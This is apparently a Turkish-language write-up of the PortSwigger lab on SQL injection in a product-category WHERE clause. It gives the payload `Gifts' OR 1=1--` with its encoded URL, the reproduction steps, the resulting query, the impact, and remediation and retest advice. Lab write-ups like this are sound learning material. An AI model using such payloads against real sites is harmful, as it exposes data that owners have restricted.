---
title: "WHERE koşulunda gizli verilerin alınmasına izin veren SQL enjeksiyonu"
description: "category değeri doğrudan bir SQL metnine yerleştiriliyor. Bir kapanış tırnağı, bir mantıksal koşul ve bir yorum dizisi ekleyerek hedeflenen metni sonlandırabilir, kendi mantığımızı ekleyebilir ve orijinal sorgunun geri kalanını etkisiz hâle getirebiliriz."
---

## Kapsam / Hedef
- Hedef: PortSwigger Web Security Academy laboratuvar örneği
- Kapsam: Yalnızca laboratuvar ortamı (gerçek hedef yok)
- Tarih: 2026-05-12

## Laboratuvar Açıklaması

Bu laboratuvar, ürün kategorisi filtresinde bir SQL enjeksiyonu zafiyeti içeriyor.

Arka uç sorgusu şöyle davranıyor:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Hedef: uygulamanın gizli/yayımlanmamış ürünleri döndürmesi için `category` parametresine SQL enjekte etmek.

## Genel bakış (neden çalışıyor)

`category` değeri doğrudan bir SQL metnine yerleştiriliyor. Bir kapanış tırnağı, bir mantıksal koşul ve bir
yorum dizisi ekleyerek hedeflenen metni sonlandırabilir, kendi mantığımızı ekleyebilir ve
orijinal sorgunun geri kalanını etkisiz hâle getirebiliriz.

Bu laboratuvarda `Gifts' OR 1=1--` payload’ı kısıtlayıcı filtreyi, yayımlanmamış ürünler dahil tüm satırlar için
doğru sonuç veren bir filtreye dönüştürüyor.

## Özet

Ürün filtresi `category` parametresini doğrudan bir SQL `WHERE` koşulunda kullanıyor. URL’ye SQL enjekte ederek
sorgu mantığı değiştiriliyor ve gizli/yayımlanmamış ürünler döndürülüyor.

## Yeniden Üretme Adımları

1. Kategori sayfasını normal şekilde açın, örneğin:
   - `/filter?category=Gifts`
2. O kategori için temel ürün listesini gözlemleyin.
3. URL’de kategori değerini SQL enjeksiyonu payload’ıyla değiştirin:
   - `Gifts' OR 1=1--`
4. Tarayıcıda kodlanmış hâlini kullanın:
   - `/filter?category=Gifts%27+OR+1=1--`
5. Sayfayı yeniden yükleyin ve yayımlanmamış olanlar dahil ek ürünlerin göründüğünü gözlemleyin.
6. Laboratuvarın çözüldüğünü doğrulayın.

## Sorgu mantığı

Hedeflenen sorgu yapısı:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Enjeksiyondan sonra:

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

`OR 1=1` her zaman doğru olduğundan kısıtlayıcı `released = 1` koşulu fiilen atlatılıyor.

## Kanıt

1) Enjeksiyondan önce, normal `Gifts` filtresiyle temel kategori görünümü:

![Temel Gifts kategori sayfası](../../assets/imported/ps-sqli-where-clause-hidden-data/01-baseline-gifts-filter.png)

2) `Gifts' OR 1=1--` SQLi payload’ı uygulandıktan sonra sayfa ek ürünler gösteriyor ve laboratuvar çözülmüş
duruma geçiyor:

![Çözülmüş durumu gösteren enjekte edilmiş kategori parametresi](../../assets/imported/ps-sqli-where-clause-hidden-data/02-url-sqli-or-1-equals-1.png)

## Etki

Filtreleme mantığındaki SQL enjeksiyonu gizli kayıtları açığa çıkarabilir ve iş kısıtlamalarını atlatabilir. Gerçek
sistemlerde benzer hatalar hassas veri ifşasına, kimlik doğrulama atlatmaya, yetki yükseltmeye veya veritabanının
tamamen ele geçirilmesine yol açabilir.

## Önem Derecesi

- Derece: Kritik
- Gerekçe: Kullanıcı girdisi üzerinden arka uç SQL sorgu mantığının doğrudan manipülasyonu.

## Öneri

- Kullanıcının kontrol ettiği tüm girdiler için parametreli sorgular / hazır ifadeler kullanın.
- Beklenen kategori değerleri için sıkı sunucu tarafı doğrulama veya izin listesi uygulayın.
- Yetkilendirme ve iş kurallarını kullanıcı kontrollü sorgu parametrelerinden bağımsız olarak zorunlu kılın.

## Düzeltme nasıl test edilir

- `' OR 1=1--`, `' UNION SELECT ...` gibi payload’larla ve kodlanmış eşdeğerleriyle yeniden test edin.
- Uygulamanın kötü niyetli girdiyi düz veri olarak ele aldığını ve hâlâ yalnızca yetkili, yayımlanmış kayıtları döndürdüğünü doğrulayın.

## Yeniden Test Planı

- `' OR 1=1--` gibi payload’larla yeniden test edin ve düz metin girdisi olarak ele alındıklarını doğrulayın.
- Yalnızca izin verilen kategorilerin beklenen, yetkili kayıtları döndürdüğünü doğrulayın.
